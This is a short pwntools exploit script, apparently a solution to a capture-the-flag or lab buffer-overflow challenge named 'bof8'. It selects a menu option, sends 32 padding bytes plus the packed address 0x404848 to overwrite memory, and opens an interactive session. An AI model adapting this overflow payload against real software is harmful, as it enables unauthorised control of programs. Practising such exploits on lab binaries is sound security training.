from pwn import *

exe = context.binary = ELF('./bof8', checksec=False)
p = process(exe.path)
if len(sys.argv) > 1 and sys.argv[1] == 'debug':
    p = gdb.debug('./bof8', '''
        b main
        c
    ''')
else:
    p = process('./bof8')

p.sendlineafter(b'> ', b'1')
payload = b'A'*32
payload += p64(0x404848)

p.sendafter(b'>', payload)

p.sendlineafter(b'> ', b'3')

p.interactive()

